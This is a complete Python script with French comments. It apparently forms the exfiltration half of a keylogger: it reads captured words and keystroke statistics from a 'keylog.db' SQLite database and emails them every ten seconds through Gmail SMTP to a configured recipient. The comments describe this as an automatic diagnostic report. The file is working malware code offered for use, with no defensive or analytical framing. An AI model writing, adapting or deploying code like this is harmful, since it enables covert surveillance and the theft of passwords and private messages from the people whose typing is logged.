
import sqlite3
import smtplib
import time

from email.message import EmailMessage


# ============================================================
# 1. CONFIGURATION SMTP GMAIL
# ============================================================

SMTP_HOST = "smtp.gmail.com"
SMTP_PORT = 587

EMAIL = "xxxxxxxxxx@gmail.com"
APP_PASSWORD = "xxxxxxxxxxxxxxxx"  # Mot de passe d'application Gmail

DESTINATAIRE = "xxxxxxxxxx@gmail.com"


# ============================================================
# 2. CONFIGURATION DE L'APPLICATION
# ============================================================

DB_PATH = "keylog.db"
INTERVALLE = 10

compteur = 0


# ============================================================
# 3. GENERATION DU RAPPORT DE DIAGNOSTIC
# ============================================================

def generer_rapport():
    with sqlite3.connect(DB_PATH) as conn:
        cursor = conn.cursor()
        rapport = []

        # Récupération des mots de la table 'words'
        cursor.execute("""
            SELECT word, timestamp
            FROM words
            ORDER BY id ASC
        """)
        rows_words = cursor.fetchall()

        if rows_words:
            mots_formates = "\n".join(
                f"  - {word} (timestamp : {ts})" for word, ts in rows_words
            )
            rapport.append(
                f"Table : words\n"
                f"Nombre d'enregistrements : {len(rows_words)}\n"
                f"Mots enregistrés :\n{mots_formates}\n"
            )
        else:
            rapport.append("Table : words\nAucun mot enregistré.\n")

        # Statistiques pour 'keys'
        cursor.execute("""
            SELECT COUNT(*), MAX(timestamp)
            FROM keys
        """)
        total_keys, derniere_activite_keys = cursor.fetchone()

        rapport.append(
            f"Table : keys\n"
            f"Nombre d'enregistrements : {total_keys}\n"
            f"Derniere activite : {derniere_activite_keys}\n"
        )

    return "\n".join(rapport)


# ============================================================
# 4. CONSTRUCTION ET ENVOI DU MESSAGE
# ============================================================

def envoyer_mail(numero: int):

    msg = EmailMessage()

    msg["Subject"] = f"Rapport keylog.db #{numero}"
    msg["From"] = EMAIL
    msg["To"] = DESTINATAIRE

    contenu = (
        f"RAPPORT AUTOMATIQUE keylog.db #{numero}\n"
        f"{'=' * 40}\n\n"
        f"Date : {time.strftime('%Y-%m-%d %H:%M:%S')}\n\n"
        f"{generer_rapport()}"
    )

    msg.set_content(contenu)

    with smtplib.SMTP(SMTP_HOST, SMTP_PORT, timeout=30) as server:

        server.starttls()

        server.login(EMAIL, APP_PASSWORD)

        server.send_message(msg)


# ============================================================
# 5. PROGRAMME PRINCIPAL
# ============================================================

def main():

    global compteur

    # Vérification de la configuration
    if (
        EMAIL == "ton_adresse@gmail.com"
        or APP_PASSWORD == "xxxxxxxxxxxxxxxx"
        or DESTINATAIRE == "destinataire@gmail.com"
    ):

        print("[ERREUR] Configuration Gmail non renseignée.")
        return

    print("\n" + "=" * 50)
    print("       SYSTEME DE RAPPORT AUTOMATIQUE")
    print("=" * 50)

    print(f"Base de données : {DB_PATH}")
    print(f"Expéditeur      : {EMAIL}")
    print(f"Destinataire    : {DESTINATAIRE}")
    print(f"Intervalle      : {INTERVALLE} secondes")

    print("=" * 50)
    print("[INFO] Programme démarré.")
    print("[INFO] Appuyez sur CTRL+C pour arrêter.")
    print("=" * 50 + "\n")

    try:

        while True:

            compteur += 1

            try:

                envoyer_mail(compteur)

                print(
                    f"[{time.strftime('%H:%M:%S')}] "
                    f"[SUCCÈS] Rapport #{compteur} envoyé."
                )

            except smtplib.SMTPAuthenticationError:

                print(
                    "[ERREUR] Authentification Gmail refusée. "
                    "Vérifiez le mot de passe d'application."
                )

                return

            except smtplib.SMTPException as e:

                print(f"[ERREUR SMTP] {e}")

            except sqlite3.Error as e:

                print(f"[ERREUR SQLITE] {e}")

            except Exception as e:

                print(f"[ERREUR INATTENDUE] {e}")

            print(f"[INFO] Prochaine vérification dans {INTERVALLE}s.\n")

            time.sleep(INTERVALLE)

    except KeyboardInterrupt:

        print("\n" + "=" * 50)
        print("[ARRÊT] Programme interrompu par l'utilisateur.")
        print(f"Rapports envoyés : {compteur}")
        print("=" * 50)


# ============================================================
# 6. POINT D'ENTRÉE DU PROGRAMME
# ============================================================

if __name__ == "__main__":
    main()
